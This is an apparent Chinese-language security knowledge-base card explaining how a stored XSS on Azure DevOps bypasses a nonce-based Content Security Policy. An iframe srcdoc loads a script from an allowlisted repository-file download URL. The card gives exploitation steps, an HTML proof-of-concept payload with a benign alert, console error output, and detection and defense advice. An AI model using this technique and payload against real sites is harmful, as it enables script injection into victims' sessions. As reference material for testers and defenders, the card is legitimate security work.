---
id: web-generic-xss-csp-allowlist-srcdoc-script-src-whitelisted-repo-file
title: CSP 白名单绕过：内联被 nonce 封死、直接插入的 script src 走 domManip/eval 被 unsafe-eval 拦——改在 iframe srcdoc 里放 `<script src>` 指向白名单域上的仓库 JS 文件
type: scenario
domain: web
path: web/generic/xss
technique: csp-allowlist-iframe-srcdoc-script-src-whitelisted-host
tags:
- xss
- csp-bypass
- srcdoc
- iframe
- csp-allowlist
- nonce
- stored-file
- azure-devops
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1351
  verified_at: '2026-12-17T08:07:57+08:00'
  notes: '已对照原文全文与全部 6 张图片核对：完整 CSP（script-src 白名单+nonce、frame-src * blob: tfs:）、直接插入 script src 经 globalEval/ajax/evalUrl/domManip 走 eval 被 unsafe-eval 拒、iframe srcdoc 内 <script src> 指向 dev.azure.com 仓库 1.js 的 Items API（download=true&resolveLfs=true&%24format=octetStream&api-version=5.0-preview.1）弹窗 dev.azure.com、两次 CSP 拒绝堆栈均与截图 02-06 一致；SaaS 无版本区间未设 affected_versions 正确；无 CVE；无 sources/source_url/原文链接；未执行原文 payload'
url: /docs/web/generic/xss/web-generic-xss-csp-allowlist-srcdoc-script-src-whitelisted-repo-file/
draft: false
kb_aliases:
- CSP 绕过 srcdoc
- iframe srcdoc script src CSP
- CSP frame-src iframe 绕过
- CSP 白名单域存 JS
- nonce CSP 绕过
- srcdoc 继承 CSP
---

## 一句话结论

当页面 CSP 为 `script-src 'unsafe-inline' <白名单域…> 'nonce-…'`（带 nonce 时 unsafe-inline 被忽略）、内联事件和内联脚本都被拦，且直接插入的 `<script src>` 还会被前端框架走 eval 而卡在 `'unsafe-eval'` 时：只要 `frame-src` 放行 iframe（如 `frame-src * blob: tfs:`）且 script-src 白名单域上存在可托管任意 JS 的内容源（如 Azure DevOps 自己仓库文件的 Git Items 下载 API），用 `<iframe srcdoc="<script src='https://dev.azure.com/.../1.js...'></script>">` 即可执行脚本——srcdoc 文档继承父页面 CSP，其 `<script src>` 落在白名单域内被放行。

## 原理

- **原始 CSP**：`default-src 'none'; script-src 'unsafe-inline' *.visualstudio.com *.dev.azure.com dev.azure.com https://cdn.vsassets.io ... 'nonce-<随机>'; frame-src * blob: tfs:; child-src * blob: tfs:; img-src http: https: blob: data:; ...`。
- **nonce 让 unsafe-inline 失效**：`script-src` 同时含 `'unsafe-inline'` 与 `'nonce-...'` 时，浏览器忽略 `unsafe-inline`（Chrome 报错原文：“Note that 'unsafe-inline' is ignored if either a hash or nonce value is present in the source list”）→ `<img onerror=...>` 等内联事件被拒。
- **内联 script 也被拒**：`<script>alert(1)</script>` 报 “Refused to execute a string as JavaScript because 'unsafe-eval' is not an allowed source of script…”——框架（vss-bundle 的 jQuery 风格实现）用 eval/globalEval 执行脚本字符串。
- **直接 `<script src>` 同样失败**：控制台堆栈 `XLHttpRequest → Function.globalEval → Function.ajax → Function.evalUrl → ini.init.domManip`——经由 innerHTML/domManip 插入的 `<script>` 会由框架用 XHR 拉取脚本内容后 eval 执行，仍需 `'unsafe-eval'`，被 CSP 拦。
- **srcdoc 绕过**：`frame-src * blob: tfs:` 允许创建 iframe；`<iframe srcdoc="...">` 的 about:srcdoc 文档继承父页面的源与 CSP。srcdoc 里的 `<script src='https://...'>` 是解析器插入的外部脚本，不走 domManip/eval，浏览器直接按 `script-src` 校验 src——`dev.azure.com` / `*.dev.azure.com` 在 script-src 白名单中，于是加载并执行。
- **白名单域上托管 JS**：Azure DevOps 自己的 Git 仓库文件可通过 Items API 下载：`https://dev.azure.com/<org>/<project>/_apis/git/repositories/<repoId>/Items?path=%2F1.js&versionDescriptor%5BversionOptions%5D=0&versionDescriptor%5BversionType%5D=0&versionDescriptor%5Bversion%5D=master&download=true&resolveLfs=true&%24format=octetStream&api-version=5.0-preview.1`（仓库中 1.js 内容 `alert(document.domain)`，仓库页面提供 Download 按钮）。该 URL 属于 `*.dev.azure.com`/`dev.azure.com`，在 script-src 白名单内。
- **结果**：srcdoc 继承父页面源（dev.azure.com），`alert(document.domain)` 弹窗显示 dev.azure.com。

## 触发条件

- 已有 HTML 注入点（本案为 Azure DevOps Markdown 渲染绕过 `$%<...>$`，见关联卡）。
- CSP：`script-src` 有可托管/返回任意 JS 的白名单域（同域仓库文件下载 API、上传目录、JSONP 等）；内联被 nonce/hash 封死；`'unsafe-eval'` 不在允许列表。
- `frame-src` 允许 iframe（如 `*`、`blob:`、`data:`）——srcdoc iframe 才建得起来。
- 白名单域返回的 JS 能被当脚本执行（无 nosniff 且 MIME 正确，或 script 标签兼容）。

## 利用步骤

1. 读 CSP：确认 script-src 白名单域与 nonce（unsafe-inline 被忽略）、确认 frame-src 允许 iframe（原文 `frame-src * blob: tfs:`）。
2. 在白名单域找 JS 托管点：在 dev.azure.com 自己的仓库里新建 `1.js`（内容 `alert(document.domain)`），点 Download 复制 Items API 链接（`.../Items?path=%2F1.js&...&download=true&resolveLfs=true&$format=octetStream&api-version=5.0-preview.1`）。
3. 先试直接 `<script src='...'>`：被框架 domManip/eval 路径拦（unsafe-eval），不执行。
4. 改用 iframe srcdoc 承载 `<script src>` 并整段包进注入 payload（Markdown 里用 `$%...$`）：
   `<iframe srcdoc="<script src='https://dev.azure.com/.../Items?path=%2F1.js&...'></script>"></iframe>`
5. 提交并让受害者浏览，srcdoc 内脚本加载执行，弹窗显示 dev.azure.com。

## PoC

```html
<iframe srcdoc="<script src='https://dev.azure.com/<org>/<project>/_apis/git/repositories/<repoId>/Items?path=%2F1.js&versionDescriptor%5BversionOptions%5D=0&versionDescriptor%5BversionType%5D=0&versionDescriptor%5Bversion%5D=master&download=true&resolveLfs=true&%24format=octetStream&api-version=5.0-preview.1'></script>"></iframe>
```

```javascript
// 仓库里的 1.js
alert(document.domain)
```

```text
# 原文控制台的两次 CSP 拒绝
1) Refused to execute inline event handler ... "script-src 'unsafe-inline' *.visualstudio.com *.dev.azure.com dev.azure.com ... 'nonce-JNv3ZUluxXSBwNijHMtlKg=='". Note that 'unsafe-inline' is ignored if either a hash or nonce value is present in the source list.
2) Refused to execute a string as JavaScript because 'unsafe-eval' is not an allowed source of script ... at Function.globalEval -> Function.ajax -> Function.evalUrl -> ini.init.domManip
```

## 变体与关联

- 变体：白名单域上的 JS 托管点也可以是上传的静态文件/头像/附件、JSONP 回调端点、开放重定向到 data: 等。
- 关联：[[web-generic-xss-csp-self-error-page-script-src-srcdoc]]（同族：default-src 'self' 下用同源错误页回显当 script 源 + iframe srcdoc 承载）；[[web-generic-xss-csp-self-jsonp-srcdoc-html-entity-quote-backslash-escape]]（srcdoc 值写 HTML 实体过转义/关键字过滤 + 同源 JSONP）；[[web-generic-xss-iframe-srcdoc-user-html]]（srcdoc 继承父源）；[[web-generic-xss-azure-devops-markdown-dollar-percent-html-injection]]（同文 HTML 注入入口，CVE-2019-0742）。
- 边界：CSP `frame-src 'none'`、iframe 被 sandbox 去掉 allow-scripts、白名单域不提供用户可控 JS、或 script-src 不含可托管的域时失效；响应带 nosniff 且 MIME 非 JS 会被拒。

## 检测与防御

- 检测：CSP report 中出现 inline event handler / unsafe-eval 拒绝；页面 DOM 出现带 `srcdoc` 的 iframe 且内含 `<script src>`；白名单域上 `Items?path=…&download=true` 一类仓库文件被作为脚本加载。
- 防御：不要用 `frame-src *`（收紧 iframe 源或 `frame-src 'none'`）；`script-src` 用 nonce + `'strict-dynamic'`，不要大白名单（`*.dev.azure.com` 这类含用户可控内容的域等于开放脚本源）；把用户可写内容源（仓库原始文件下载、上传目录）放到独立域名或加 `Content-Disposition: attachment`、nosniff；避免用 eval/globalEval 注入脚本。
